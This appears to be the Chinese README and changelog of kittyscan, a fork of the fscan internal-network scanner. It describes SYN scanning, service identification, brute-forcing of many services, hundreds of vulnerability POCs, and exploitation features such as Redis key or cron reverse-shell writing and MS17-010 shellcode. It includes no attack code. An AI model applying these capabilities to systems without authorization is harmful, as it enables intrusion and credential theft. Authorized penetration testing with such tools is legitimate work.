# kittyscan v1.4

[English][url-docen]

> **本项目基于 [fscan](https://github.com/shadow1ng/fscan) 1.8.4 二次开发**（MIT License · Copyright (c) 2021 shadow1ng），
> 保留原作者版权与许可声明，详见 [LICENSE.txt](LICENSE.txt)。
> 相对原版的全部差异见下方 **第 3 节《相对 fscan 1.8.4 的更新与修复》**，v1.0 / v1.1 阶段的逐项变更明细见 [CHANGELOG\_v1.0.md](CHANGELOG_v1.0.md)。
> 
> ⚠️ **免责声明**：本工具仅限在**已获明确授权**的环境中使用。禁止对未授权目标进行扫描或攻击；因滥用造成的任何后果由使用者自行承担。

# 1. 简介

一款内网综合扫描工具，方便一键自动化、全方位漏扫扫描。
支持主机存活探测、端口扫描、常见服务的爆破、MS17-010、Redis 批量写公钥、计划任务反弹 shell、读取 Win 网卡信息、Web 指纹识别、Web 漏洞扫描、NetBIOS 探测、域控识别等功能。

kittyscan 在 fscan 1.8.4 的基础上，沿五个方向持续改进：

- **覆盖更广**：服务插件 24 → 41，POC 386 → 688 → **701**，默认端口 21 → 143 → **186**（与 Web 端口合并全扫 **352**），密码字典 70 → 100+ → **184**、SNMP community 17 → **35**，爆破服务同步扩充；v1.3 起 Web 指纹规则 206 → 7,611 条（含品牌家族合并组与长尾小众产品，仅识别不收敛）；
- **判定更准**：按 nuclei 模板收紧指纹规则与 POC 误报（复活 3 条失效规则、剔除只判 `status=200` 的高误报 POC），POC 引擎的响应头键、GBK 编码、超时等判定细节逐项修正；
- **跑得更稳**：数据库爆破无超时挂死、RDP 爆破死锁、727 个并发 DATA RACE、Redis RESP 解析错位等稳定性问题全部修复，并通过 `-race`、真实环境、靶机三类验证；
- **识别驱动（v1.3 核心）**：新增服务识别层 —— 端口开放后先做 banner/协议/TLS 探测，输出 `[port] ip:port(服务)` 并**精准派发**对应爆破/未授权插件，识别失败回退 WebTitle + 端口表双轨兜底；公网 Quake 14 服务非标端口实测，活特征口径识别率 90%~100%。
- **扫得更快更隐蔽（v1.4 核心）**：Windows masscan 式异步 SYN 半开引擎（纯 Go P/Invoke 直调 Npcap，**CGO=0 与六平台编译不变**），默认 SYN 优先、权限/Npcap 缺失自动降级 Connect（`-tcp` 强制回 Connect）；自动速率按路径分级（同网段 3000 / 过网关 500pps，`-synrate` 可覆盖）+ 每探测补发 2 次防公网丢包；同网关 1-2000 实测 SYN ~5.6s vs connect ~55.9s（约 10 倍），公网 1-10000 裸跑三连 3/3 全中（见 3.2/3.4）。

# 2. 主要功能

1. 信息搜集：

- 存活探测（ICMP / `-ping`）
- 端口扫描（**默认优先 SYN 半开引擎（v1.4）**：Linux 需 root、Windows 需管理员+Npcap，不可用自动降级 TCP Connect；`-tcp` 强制 Connect）
- **服务识别**（v1.3）：开放端口逐个做 banner/协议主动探测（SSH/FTP/Telnet/VNC/Rsync/MySQL/MSSQL/PostgreSQL/MongoDB/Redis/Memcached/Kafka/RDP/AMQP 等 + TLS-Web/TLS-Redis/TLS-AMQP），输出 `[port] ip:port(服务)` 后缀并派发对应插件；识别失败回退 Web 标题与端口表
- 流水线调度：发现端口即并行触发 WebTitle 与服务爆破

2. 爆破功能：

- 各类服务爆破：SSH、SMB、RDP、**WinRM**、FTP、Telnet、VNC、SVN、LDAP、Elasticsearch、Tomcat、WebLogic、ActiveMQ、RabbitMQ、Kafka、Zookeeper、Rsync、SNMP 等
- 数据库密码爆破：MySQL、MSSQL、PostgreSQL、Oracle、Redis、MongoDB 等
- `-br N` 单目标爆破并发（对**全部**爆破模块生效，默认 1 = 串行）

3. 系统信息、漏洞扫描：

- NetBIOS 探测、域控识别
- 获取目标网卡信息
- 高危漏洞扫描（MS17-010 等）

4. Web 探测：

- WebTitle 探测
- Web 指纹识别（常见 CMS、OA 框架等）
- **纯指纹模式**：`-m finger`（先端口扫描再识别指纹）、`-m fingeronly`（跳过端口扫描，直接按 Web 端口探测）
- Web 漏洞扫描（WebLogic、Struts2 等，支持 xray 格式 POC），DnsLog 反连检测默认开启（`-nodns` 关闭，`-ceye-key`/`-ceye-domain` 可覆盖凭据）

5. 漏洞利用：

- Redis 写公钥或写计划任务
- SSH 命令执行
- MS17017 利用（植入 shellcode），如添加用户等

6. 输出与其他：

- 标签化彩色输出：`[port]` / `[web]` / `[info]` / `[vul]`，POC 命中附完整请求、匹配表达式与响应片段
- `-json` NDJSON 结果输出、`-silent` 静默、`-nocolor` 去色
- Ctrl+C 优雅退出（停止派发 → 在途结果落盘 → 打印完成统计）
- 随机扫描延迟（默认开启，`-nodelay` 关闭）、`-tls` 最低 TLS 版本、`-maxconns` 每主机连接数、7 个最新 User-Agent 随机轮换

# 3. 相对 fscan 1.8.4 的更新与修复

## 3.1 规模对比

| 项目 | fscan 1.8.4 | kittyscan v1.4 |
| --- | --- | --- |
| 服务插件（`Plugins/*.go`） | 24 | **41** |
| POC（`WebScan/pocs/*.yml`） | 386 | **701** |
| Web 指纹规则（`RuleDatas` 条目） | 206 | **7,611** |
| 默认扫描端口 | 21 | **186**（与 Web 端口合并默认全扫 352） |
| Go 源码行数 | 约 7,700 | **约 22,300** |

默认行为差异：

| 项目 | fscan 1.8.4 | kittyscan v1.4 |
| --- | --- | --- |
| 默认线程数 `-t` | 600 | 100（更隐蔽） |
| 默认输出文件 `-o` | `result.txt` | `output.txt` |
| DnsLog 反连检测 | 默认关闭（`-dns` 开启） | **默认开启**（`-nodns` 关闭） |
| 扫描延迟 | 无 | 默认随机延迟（`-nodelay` 关闭） |
| 代理参数 | `-proxy` + `-socks5` 两个参数 | 统一为 `-proxy`（按协议分流，见 3.2） |
| 帮助 | 无 | `-help` 中文帮助 / `-hen` 英文帮助（均带样例） |

## 3.2 新增功能

### SYN 半开扫描引擎（v1.4 核心）

> 原版 fscan 只有 TCP Connect。v1.4 为 Windows 引入 **masscan 式异步无状态 SYN 引擎**（`Plugins/synasync.go` + `Plugins/synasync_windows.go`，纯 Go P/Invoke 直调 Npcap/wpcap，**不引入 cgo、CGO=0 与六平台交叉编译链路不变**；原版与 v1.3 均无这两个文件）：

- **默认 SYN 优先 + 自动降级**：无参数即先试半开引擎，无 root/管理员/Npcap 时打印具体原因并回退 TCP Connect（结果语义不变）；`-tcp` 强制 Connect，`-syn` 保留兼容
- **无状态异步收发（masscan/zmap 同款模型）**：发送队列 + 集中收包判定 + 100ms 超时/重传桶 + 令牌限速 + 在途探测上限 30 万；每探测首发 + **2 次补发**（约 0.5s/1.5s，均在 `-time` 窗口内），向内核协议栈重传节奏看齐
- **自动速率按路径分级**：目标全部同网段 3000pps、任一过网关 500pps——公网家用 NAT 会话/运营商 QoS/目标抗扫描限速会丢包（实测 3000pps 每轮漏 1-2 端口、1000pps 2/3、500pps 3/3 全中）；`-synrate` 显式指定最高优先，负数不限速
- **完整二层实现**：GetBestRoute 选路 → 系统 ARP 表（GetIpNetTable，3 秒快照）优先 → SendARP 兜底（正缓存 5 分钟/负缓存 5 秒）→ `net.Interfaces` 取源 MAC；本地/回环目标自动回落 connect
- **低痕迹**：判定开放立即发 RST 关闭对端半开连接（seq 取 SYN-ACK 的 ack，RFC793 可接受序列），对端不留 ESTABLISHED；`KITTYSYN_DEBUG=1` 输出毫秒级时间戳诊断，正式模式引擎零输出
- **Linux 不受影响**：`-syn` 沿用既有逐端口 raw socket 实现（`synscan_linux.go` 未改动）

### 服务识别驱动派发（v1.3 核心）

> 原版 fscan 按端口表盲派发（扫到 22 就打 SSH 字典）。v1.3 起改为**识别优先**（`Plugins/identify.go`，原版无此文件）：

- **三阶段识别**：阶段1 连接后先发 HTTP GET 同时收取先发 banner（SSH/FTP/Telnet/VNC/Rsync/MySQL/MariaDB/SMTP 等按响应特征分类）→ 阶段2 协议主动探测（Redis/Memcached/MongoDB/MSSQL/PostgreSQL/Kafka/RDP/AMQP 八探针**并发**执行，总耗时 sum→max）→ 阶段3 TLS 探测（TLS-Web / TLS-Redis / TLS-AMQP）
- **一行成型输出**：`[port] ip:port(服务)`（如 `[port] 5.161.195.106:22(ssh)`，web 归一显示为 `http`；指纹 `[info]` 与 `[web]` 不变）
- **精准派发**：识别命中 → `ServicePluginKey` 直接调用对应爆破/未授权插件——**非标端口（2222/6380/13389/27018…）全部可触发**，不依赖固定端口表；识别失败 → 回退原路径（WebTitle + 端口表兜底）
- **双轨制端口表**：已识别的 13 服务仅保留 1 个兜底端口；identify 永远测不出的服务（Oracle/LDAP/SNMP/SVN/ActiveMQ/RTSP 等无探针）保留完整非标端口兜底集合，消除"扫了却无插件派发"的白扫
- **公网实测**：Quake 14 服务 × 各 60 资产、**全部避开兜底端口**——活特征口径识别率 90%~100%（详见 3.4）

### 新增服务插件（原版 24 个 → 41 个）

> 下列插件原版 fscan 1.8.4 均不具备。扩展目的是把常见高价值中间件、数据库、存储与远程管理服务纳入**未授权检测与弱口令爆破**的覆盖范围。

| 插件（端口） | 功能 | 扩展目的 |
| --- | --- | --- |
| Elasticsearch (9200) | 未授权访问检测 + Basic Auth 口令爆破 | 云原生/日志存储未授权是重灾区 |
| Tomcat (8080) | Manager Basic Auth 口令爆破 | 高频 Java 中间件弱口令 |
| WebLogic (7001) | 控制台表单登录爆破 | 国产高价值 Java 中间件 |
| ActiveMQ (8161/61616) | 未授权检测 + 管理台口令爆破 | 消息队列未授权与弱口令 |
| VNC (5900) | RFB 协议 DES 加密口令爆破 | 远程桌面弱口令 |
| SVN (3690) | HTTP OPTIONS 探测 + Basic Auth 爆破 | 源码泄露入口 |
| LDAP (389/5000/636) | 原生 LDAP Bind 口令爆破 | 域环境凭据碰撞 |
| Zookeeper (2181) | 四字命令 `ruok` 健康/未授权检测 | 分布式协调服务未授权 |
| Kafka (9092) | Metadata 请求未授权探测 | 消息队列未授权 |
| RabbitMQ (15672) | HTTP API `/api/overview` 未授权检测 | 管理台未授权 |
| Rsync (873) | 协议握手、模块列表枚举与口令爆破 | 备份/源码泄露 |
| Telnet (23) | TCP 连接 + 口令爆破 | 明文协议弱口令 |
| SNMP (161/UDP) | UDP GET sysDescr，community 爆破 | 网络设备信息泄露 |
| RTSP (554) | 流媒体协议探测与口令爆破 | 摄像头/流媒体弱口令 |
| WinRM (5985/5986) | WS-Man + 完整 NTLM Type1/2/3 口令爆破 | Windows 远程管理弱口令（带 canary 防误报） |

### 其他新增能力

- **SNMP 派发断链修复（2026-12-04，本项目自身缺陷）**：端口扫描只发 TCP，UDP/161 永远判不到"开放" → 注册在 `PluginMap["161"]` 的 `SnmpScan` **一次都没执行过**（实测 `-h x -p161 -m snmp` 得 `0/0`，同一目标改用 `-hf` 写 `ip:161` 才能出结果）。修复：新增 `common.UDPPorts` / `UDPCandidates()`（含 `-pn` 排除、`-p/-pa/-portf` 显式端口识别、每主机上限 8 个防 `-p 1-65535` 打爆），端口扫描后对候选端口先做 **SNMP 探针**（团体名字典前 3 个 × `Timeout/12`≈250ms，**接受任何合法应答**——团体名不符时合规 agent 也会回错误 PDU，故**响应型设备零漏报**），**命中才派发并打标**：`identify` 据标打 `(snmp)` 后缀并经 `ServicePluginKey` 直接派发（**非 161 端口同样生效**），同时跳过必然失败的 webtitle；未命中则不派发、不打 `[port]`（不产生假阳性），代价约 0.8s/主机。漏报边界：**丢包型 agent**（团体名不符即静默丢弃）且团体名字典前 3 之外——但即便强行走爆破也会被 `ErrJudge` 连续 3 次超时停掉，与既有爆破行为一致，非本次新增。实测 7 组全过：161/非标 1161 有 agent 均出 `[port] ... (snmp)` + `[vul] community: public`、无 agent 零输出、`-m snmp`（不带 `-p`）由 `0/0` 变为可出结果、HTTP 与显式关闭端口回归正常。**归属：fscan 1.8.4 全库 grep 无任何 SNMP/UDP 派发代码，故属本项目 SNMP 能力自身的缺陷修复，不计入"相对原版修复"。**
- **纯指纹识别模式**：`-m finger` / `-m fingeronly`（只出指纹，不跑 POC、不爆破）
- **SYN 半连接扫描（默认引擎，v1.4）**：默认自动优先 SYN 半开（Linux root 原始套接字；Windows x64/arm64 走 Npcap 异步引擎——masscan 式无状态收发，支持 `-synrate` 限速与自动重传），权限/Npcap 缺失自动降级 TCP Connect；`-tcp` 强制走 TCP Connect，`-syn` 保留兼容
- **中英文帮助**：`-help` / `-hen`，每个参数带示例
- **反连凭据可覆盖**：`-ceye-key` / `-ceye-domain`
- **统一代理入口 `-proxy`**：
  - `-proxy http://...` → 仅 HTTP（Web/POC）出口，端口扫描与爆破等 TCP 流量直连；
  - `-proxy socks5://...` → 全局代理，所有 TCP 拨号与 Web/POC 请求均走代理（自动跳过 ICMP 探测）；
  - 支持 `host:port`、纯端口、`-proxy 1`（Burp）、`-proxy 2`（SOCKS5）等快捷写法；**原 `-socks5` 已并入本参数，老脚本需改写为 `-proxy socks5://...`**
- **输出增强**：`[port]/[web]/[info]/[vul]` 标签化彩色输出；POC 命中输出完整请求、Match 表达式与 Response 片段
- **内网未授权枚举（v1.4，2026-11-07）**：
  - **LDAP 匿名可读检测**（`Plugins/ldap.go` `LdapAnonEnum`，`LdapScan` 顶部调用，`-nobr` 也执行）：匿名 simple bind → RootDSE 取 `namingContexts`（**只用来定搜索 base，绝不因此告警**——AD/OpenLDAP 默认允许匿名读 RootDSE 属正常配置）→ 在 base 上 subtree 搜索 `(objectClass=user)`/`(objectClass=person)`，**只有真翻出 ≥1 条条目才报** `[vul] LDAP ... anonymous bind 可匿名读取用户条目`；5000/389/636（636 走 TLS）全覆盖，BER 编解码手写并按 RFC 4511 校验，解析异常一律静默、不 panic
  - **SMB 空会话共享枚举**（新文件 `Plugins/smbnull.go`，`SmbScan` 顶部调用，`-nobr` 也执行）：go-smb2 用空用户 + guest 两种无凭据身份各建一次会话，`ListSharenames()`（IPC$→srvsvc→NetShareEnum）**真列出共享名才报** `[vul] SMB ... null session 可枚举共享`；拨号失败/空会话被禁/枚举失败/0 条一律静默（服务端加固关闭空会话是正常配置，不刷噪音），连接与会话全部 `defer` 关闭并设绝对 deadline
  - 与既有能力互补：FTP 匿名、Redis/ES/MongoDB/Memcached/Kafka/Zookeeper/RabbitMQ/ActiveMQ/RTSP/Rsync/SVN 未授权检测保持不变
- **结构化 HTML 报告（v1.4，`-o report.html`）**：输出文件名以 `.html`/`.htm` 结尾时自动改走 HTML 报告——**漏洞 / Web 指纹 / 端口 / 存活主机 / 其他输出** 各自独立分区（顶部导航带计数），区内自带搜索过滤、分页与"复制本区"；大结果不卡的四条措施：数据仅以 JSON 内嵌（初始 DOM 极小）、分区首次展开才渲染、**每区固定 200 条/页**、POC 请求响应长文本默认折叠；扫描期间每 3 秒整文件原子替换（先写 `.tmp` 再 rename，任何时刻打开都完整，页面显示"扫描进行中"），结束或 Ctrl+C 收尾置 `done=1`；`-json` 与 `.html` 同时给出时 `.html` 优先，其余扩展名（`.txt` 等）逐行追加写行为完全不变
- **内网弹药 POC 扩充（2026-11-07，690 → 701，+11）**：Log4Shell `CVE-2021-44228`（1 个参数点 + 18 个请求头注入，纯反连判定）、Spring4Shell `CVE-2022-22965`、WebLogic `CVE-2020-14882`（控制台双编码穿越 + `FileSystemXmlApplicationContext` 反连，且要求响应头含 `ADMINCONSOLESESSION`，双条件 AND）、Struts2 `S2-057 CVE-2018-11776`（执行 `/etc/passwd` 回显 `root:*:0:0:` + 200）、Docker Remote API 2375 未授权、Kubelet 10250 `/pods` 与 apiserver `/api/v1/pods` 未授权、HDFS NameNode `/jmx` 未授权、Prometheus `/api/v1/targets` 未授权、Consul `/v1/health/service/consul` 与 `/v1/kv/?recurse` 未授权、Yarn `new-application` 未授权（by-design RCE）。**每条都先抓到真实来源再落库**（nuclei-templates raw / 官方 API 文档 / Apache 源码注释 / vulhub），判定一律含组件特有字段，11 个全部经假服务端正向验证或实测 payload 发出；反连型 3 个依赖出网，隔离内网加 `-nodns` 会被直接跳过（`check.go` `skip_nodns`），不空等不外联
- **端口 / 字典 / POC 扩展**：默认端口 21 → 143 → 186（2026-11-07 内网弹药扩容，新增 43 个此前两个端口表都没有的内网高频端口：域控 GC 3268/3269、K8s 2376/2380/4194/10255/10256、监控 5601/9600/9700/3001、大数据 50070/9870/16010-16030/4040/5984/9042、邮件 25/1025/1352/1883、共享 3260/548/631/515、工控 102/502/2404/44818/47808/1962/10242、安防 34567/37777/37778/6036、VPN 1194/10443、DB2 50000；与 Web 端口合并全扫 352）；密码字典 70 → 100+ → 184（年份变体、键盘序列、服务默认口令等）+ 9 个新服务的账号字典 + **16 个服务专属口令**（Oracle `change_on_install/manager`、ES `changeme`、Tomcat `s3cret/role1`、Redis `foobared`、WebLogic `welcome1` 等）+ **`ServicePassLimit` 分层限量**（24 处爆破循环统一改走 `common.PassDict(服务)`：专属口令在前、全局在后、按服务截断——扩字典但不放大爆破量；`-pwda` 追加的口令前置，永不被截断）+ SNMP community 17 → 35（补 huawei/h3c/ruijie/sangfor/zte/nms/snmpd/gateway/cctv 等厂商默认）；POC 386 → 688 → 701（含 Spring Actuator、VMware、Nacos、国产 OA/CMS 等），入库前按误报审查剔除 11 个只判 `status=200` 的高误报 POC
- **时间盲注支持**：POC 规则 `response.duration >= 秒数`
- **POC 字段扩展**：支持 `response.raw_header`（原始响应头）与 `output` 变量提取，供 POC 做更细匹配与二次请求取值
- **POC 规则短路字段**：`stop_if_match`（本条命中即停并判定本组命中，OR 型"找到就收工"）/ `stop_if_mismatch`（本条不命中即停，与顺序 AND 链默认行为一致），语义对齐 afrog/xray
- **POC 基准支持路径前缀**：原始 URL 自带子目录时，根与该目录都会作为基准 —— `-u http://h/app/dev/api/login.html` 会打 `http://h/` 与 `http://h/app/dev/api/`（该条不受 `-no302base` 影响）
- **302 跳转派生 POC 基准**（默认开启，`-no302base` 关闭）：在上述两条基准之外，同域跳子目录则追加该目录前缀（如 `http://host/dev/`），跳根级文件（`/login.html`）不追加；跨域则追加新 host 的根（忽略其路径深度）
- **Ctrl+C 优雅退出**：停止派发新任务 → 在途结果落盘（8s 兜底）→ 打印完成统计 → 退出码 130
- **工程化**：`build.py` 一键多平台构建（UPX 压缩可选，未安装自动跳过）
- **SMB 双协议自动路由（v1.3）**：445 分支四路派发（Web + MS17-010 + SMB 爆破 + **SmbGhost 自动检测**——原版 `AddScan("1000002"...)` 处于注释禁用状态）；`smb_probe` 方言探测（复用 negotiate 报文读 `\xffSMB`/`\xfeSMB` 魔数）按方言路由 smb1(stacktitan)/smb2(go-smb2) 后端，全字典单遍不双倍；`-hash` 直走 smb2、`-m smb2` 语义不变
- **POC 收敛三策略（v1.3）**：① 指纹收敛轮**固定并入通用白名单**（`sensitive-file-exposure`、`common-endpoint-exposure` 等 5 个基础暴露面 POC——否则命中指纹的站点反而跳过 `.git/config`、`/actuator` 等基础探测）② 指纹有映射但收敛 **0 命中 → 回退全量**（原静默空转 0 个）③ **多指纹并集去重**：每基准只打一轮 = 各指纹 POC 集的去重并集（原 K 个无映射指纹 = K 轮完全重复的全量；实测双指纹 1539→774，全量 ⊇ 收敛集零漏报）
- **`-full` 升级为强制全量（v1.3）**：原版仅 Shiro 全部 Key → 现为 `filterPoc` 顶部最强覆盖，**每个 URL 跳过指纹收敛/-pocname 筛选执行全量 688 POC**（Shiro 全 Key 行为保留）
- **Web 指纹库 206 → 7,611 条（v1.3）**：chunsou 指纹库两批精选 7,404 条（品牌家族合并组 + 长尾小众产品），kw 级质量过滤（≥6 字符或含路径）、`icon_hash` 与短词高危排除、家族/单体防重；**仅识别不加映射**（不改 `PocDatas` 收敛表——误报最坏代价为 `[info]` 标注 + 该轮全量，不漏报）
- **connect 扫描 RST 关闭（v1.3）**：`SetLinger(0)` 关闭即 RST 不进 TIME_WAIT，防 Windows 动态端口（约 16k）高速扫大端口段耗尽（`WSAEADDRNOTAVAIL` 漏报）；TIME_WAIT 对照实测扫描器新增 0

## 3.3 相对 fscan 1.8.4 的修复与优化

> 下表以原版 1.8.4 为基准**集中列示**（新增插件自身的实现细节不在此列，其功能与目的见 3.2）。

| 类别 | 修复与优化 |
| --- | --- |
| 稳定性 | Postgres/MySQL/MSSQL 无 IO 超时 → 目标不回包时爆破**永久挂死**（实测 blackhole 30s+ → 2.2s 正常退出）；RDP 爆破成功即死锁（`brlist` 改带缓冲，成功/失败路径都能收尾）；RDP 连接路径并发 DATA RACE → `-race` 复测归零（修复前 727 个）；CIDR `/7`\\~`/0` 无上限展开导致 OOM → 上限 65536 + 明确提示并跳过该目标 |
| 崩溃隔离（2026-12-04） | **grdp 库内监听器 panic 会打死整个扫描进程**（`fscan 1.8.4` 同栈实测复现）：`callListeners` 给每个监听器单起一个 goroutine（`emitter.go:201`），只有设置过 `RecoverWith` 才 recover（`emitter.go:207`）而库里从未设置 → 服务器 GCC 应答缺少 `ServerSecurityData` 时 `mcs.go:408` 把 nil 塞进 `serverData[1]`，`sec.go:460` 判定走标准 RDP 安全层后调 `sendClientRandom()`，`sec.go:630` 对空指针取偏移 0x10 的 `ServerRandom` → nil pointer dereference 直接 `os.Exit` 级崩溃（用户线上 `-hf xxx.txt` 扫到伪 RDP 端口即触发）。修复：给 `tpkt/x224/mcs/sec/pdu` 五层 emitter 全挂库自带恢复器，把 panic 收敛为 `ErrRdpProtocolBroken` 并**立即停止该目标**的剩余爆破（不空转整本字典、不崩进程）。验证分两层：①按生产拓扑触发该栈，断言 panic 被恢复器捕获；②字节级假 RDP 服务端（X.224 Connection Confirm → MCS Connect-Response 故意回垃圾 GCC → AttachUserConfirm → 两次 ChannelJoinConfirm）走**真实 `RdpConn/Login` 全链路**触发同一崩溃，断言返回 `ErrRdpProtocolBroken`（验证脚本未入库） |
| -hf 目标解析（2026-12-04） | ① **显式目标被静默吞掉**：`-m portscan` 的提前 return 排在 `-hf` 的 `ip:port`/`cidr:port` 处理**之前**（原版 `scanner.go:42-45` 先 return、`:47` 才处理 HostPort），实测同一混合文件 `-m portscan` 只出 4 个目标、`-m all` 出 6 个 → 把 HostPort 派发抽成 `dispatchHostPort` 闭包，提前 return 前先派发一次（处理完置 `common.HostPort = nil`，第二次调用为空操作，其余模式行为不变），现两种模式均 6 个全出；② **解析失败静默丢弃**：URL 行（含 `://`）会被 `parseIP` 的 `Contains("/")` 分支送进 `ParseCIDR` 无声失败，非法 IP/CIDR 同样无声 `return nil`（原版 `ParseIP.go:210-224` 对 `ParseIPs` 空结果零提示，`grep 跳过行` 于原版=0）→ 现逐行提示：URL 行「请改用 -u / -uf 指定」、非法行「需为合法 IP/CIDR/IP段/域名；超大网段见上方提示」、非法端口行计入汇总，汇总改为「跳过 N 行注释, 修正 N 行含空格的IP, 跳过 N 行无效」。实测混合文件（ip / ip:port / cidr / cidr:port / ip段 / 域名 / URL / 注释 / 非法端口 / 非法IP / 超大网段）告警齐全、6 个有效目标全部下发，`-m all` 与无 `-hf` 扫描回归正常，四平台编译通过 |
| 代理全链路（2026-12-04） | **`-proxy socks5://` 号称全局代理，实际大量拨号绕过**（原版 grep 核实同样存在：fscan 的 `-socks5` 帮助写 "will be used in tcp connection"，但其 `Plugins` 里 `net.DialTimeout/net.Dial` 命中 `smb2.go`、`ms17010-exp.go`×3、`NetBIOS.go:95`(UDP)）→ 收敛为单一拨号点 `WrapperTCP`：①9 处裸 TCP 拨号改 `common.WrapperTcpWithTimeout`（ssh / ftp(控制+PASV) / vnc / rsync×3 / rtsp×7 / smb2 / smbnull / ms17010-exp×3 / ldap 含 LDAPS 改为"先统一拨号再 `tls.Client` 握手"）；②`winrm` 自建 Transport 的 `pin.DialContext` 改 `WrapperTcpWithTimeoutCtx`（保留 ctx 取消）；③7 个自建 `&http.Client{}`（activemq/elasticsearch/rabbitmq/svn/tomcat/weblogic/winrm）经 `EnableGlobalHTTPProxy` 把 `http.DefaultTransport` 换成 SOCKS5 拨号副本（**仅 socks5 时替换，无代理时 Go 原生实现逐字不变**）；④SYN 半连接是裸包、无法走代理（该引擎为本项目 v1.3 新增，原版无）→ socks5 下强制 `TcpScan` 并提示，否则默认"SYN 优先"会绕过代理直发，内网目标 `alive=0` 整轮空扫；⑤UDP（SNMP/NetBIOS-137）`x/net/proxy` 无 ASSOCIATE → 跳过并明说原因，不静默超时；⑥`flag.go` 帮助文本改为真实覆盖面。**验证**：自建带日志 SOCKS5 + `-hf` 直接派发 10 个服务目标 → 代理日志 **884 次 CONNECT** 覆盖 21/22/445/554/873/5900/5985/8080/18999（161 仅 identify 的 TCP banner 探测，SNMP 爆破按设计跳过并提示），HTTP 侧报错形如 `socks connect tcp 127.0.0.1:1080->目标`；代理下打印"已回退 TCP Connect"且 `Scan mode: TCP Connect`；**无代理回归**：SYN 默认优先、`[port](snmp)`+`[vul]`、`[port](http)`+`[web]`+`[info]` 全部照常；**第二批·SQL 四件套**：mssql/mysql/postgres/oracle 原用 `sql.Open` 由驱动内部 `net.Dial` 直连（原版四插件同样 `sql.Open`，grep 核实）→ 新增 `Plugins/sqldial.go` 的 `openSQL`：**无代理仍走原 `sql.Open` 逐字一致**，socks5 下 mysql 经 `RegisterDialContext("tcp",…)`、postgres/mssql/oracle 经各自 Connector 注入统一 `sqlDialer`（一个类型同时实现三套驱动接口）→ 全部落到 `WrapperTcp`；`gofmt`/`go vet`/`go test` + 四平台编译通过 |
| 漏报与越界 | POC 响应 header 键大小写不一致 → `no such key` 使约 30 个 POC 永久失效（含**原版** POC `alibaba-nacos`）→ canonical/小写双写；302 跨域把 POC 打到外部域名且漏掉原始目标 → 基准显式计算（见 3.2）；`-hn` 对 `-hf` 的 `ip:port` 目标失效（授权边界）→ 过滤前移到 `ParseIP` 源头；`-pa` 追加端口破坏端口收敛；ICMP 一对多映射使 `localhost` 与 `127.0.0.1` 只报一个存活；GBK 页面中文指纹不命中（原版解码发生在指纹注入之后）→ 解码提前到注入之前；`-br` 原版仅 RDP 生效 → 扩展到全部爆破模块（实测约 3.6 倍提速）；`-nobr` 由连带跳过漏洞检测改为只跳爆破 |
| 误报控制 | fcgi 系统性误报判定修正；指纹规则收紧 5 条（依据 nuclei 模板）并复活 3 条失效规则；Redis `-rf`/`-rs` 写入失败时跳过配置恢复 → 可能覆盖目标真实公钥，恢复改为 `defer` 覆盖全部返回路径 |
| 输出与交互 | `-silent` 原版仅 1 处生效点 → 现全局 17 处收敛（状态行/加载汇总均静默）；`-json` 输出保证为合法 NDJSON；非法参数与非法目标由静默改为明确报错；`os.Stdout` 实时刷新（原版 Windows 下输出卡顿）；`-rf`/`-sshkey`/`-pocpath` 支持 BOM/UTF-16 编码文件；爆破超时分级（SSH 1s / 其他 2s） |
| 识别与爆破（v1.3） | 爆破超时一刀切（原 `CheckErrs` 首个错误即停整个目标）→ **连续 3 次超时才停**、认证拒绝/成功清零计数、致命错误立即停（`ErrJudge`，24 个爆破点全接入）；server-first banner 竞态（阶段1 先发 GET 后对端 RST 丢弃缓冲 banner → VNC/MySQL/FTP/Telnet 漏识别）→ 阶段1b 纯读补探测；MySQL 残截 greeting 与 host-not-allowed ERR 包（code 1130）漏识别 → 1b 触发放宽 + ERR 包判定；Telnet IAC 首字节判定过窄 + 文本 banner 无判定 → `Contains` IAC + 关键词判定；stage2 协议探测串行预算耗尽（静默目标逐个吃满 3s，`postgres`/`rdp` 探针永远轮不到）→ 八探针并发（sum→max：13389 真 RDP 识别 0%→80%、5433 68%→93%）；SSH 爆破超时 2s→3s（公网跨省 RTT） |

## 3.4 验证情况

- **socks5 代理全链路（2026-12-04）**：自建带日志 SOCKS5 服务端 + `-hf` 直接派发 10 个服务目标（21/22/445/554/873/5900/5985/8080/161/18999）→ 代理日志 **884 次 `CONNECT`** 全部经过代理，HTTP 报错直接带 `socks connect tcp 127.0.0.1:1080->目标`；代理下自动打印"禁用 SYN 半连接…已回退 TCP Connect"且 `Scan mode: TCP Connect`；UDP 服务打印"跳过 SNMP 爆破…UDP ASSOCIATE"；**无代理回归**（SYN 默认、`[port](snmp)`+`[vul]`、`[port](http)`+`[web]`+`[info]`）全部照常
- **socks5 全链路·SQL 四件套（2026-12-04 第二批）**：带日志 SOCKS5 实测四库爆破全部经代理（错误形如 `socks connect tcp 127.0.0.1:1080->127.0.0.1:3306`，mysql 540 / psql 540 / oracle 640 / mssql 450 条），**无代理对照 0 条 socks 字样**、报错仍为 `actively refused`；测试环境排障留档：本机 Python 阻塞/非阻塞 connect 对关闭端口均需 ~2s（Go 同端口 0–3ms），曾把 mysql/psql 误判成 `context deadline exceeded`，与产品代码无关——实测我们的封装相对原生 `x/net/proxy` 仅 +1ms
- 每批改动均通过 **Windows + `GOOS=linux` 双平台编译**，`gofmt` / `go vet` 干净
- `-race`（CGO + GCC）：RDP 路径竞态修复后 **5 轮复测全部为 0**
- **RDP 崩溃隔离（2026-12-04）**：单测按生产拓扑复现（`sec.NewClient(mcs)` + `mcs.Emit("connect")`，`serverData[1]` 传 typed-nil 模拟服务器未回安全数据），崩溃栈与用户线上截图**逐行一致**（`sec.go:630 +0x11a`、`addr=0x10`、`emitter.go:226/201`）；挂恢复器后同一用例捕获 `nil pointer dereference` 并正常返回，`go test -race` 通过，`gofmt`/`go vet` 干净，windows+linux × amd64/386 四平台 `CGO=0` 编译通过
- **RDP 崩溃隔离·真实二进制前后对比（2026-12-04）**：起字节级假 RDP 服务端（GCC 故意不回安全数据），同一命令 `-m rdp -tcp -np -t 1 -br 1 -debug 0` 分别跑**未修复的旧二进制**（`output/kittyscan_win64.exe`，2026-11-12 构建）与**修复版**：旧版 `panic: runtime error: invalid memory address or nil pointer dereference [signal 0xc0000005 addr=0x10]` + `sec.go:630` 整进程崩溃退出；修复版退出码 0、`[port]` 正常上报、打一行 `已完成 0/1 [-] rdp 127.0.0.1:14014 协议响应不完整(库内panic已捕获)，停止该目标爆破: ... nil pointer dereference` 后 `已完成 1/1` 正常结束（注意：默认 `-debug 60` 有进度节流，扫描开始 60 秒内的错误行不打印，要看即时输出加 `-debug 0`）
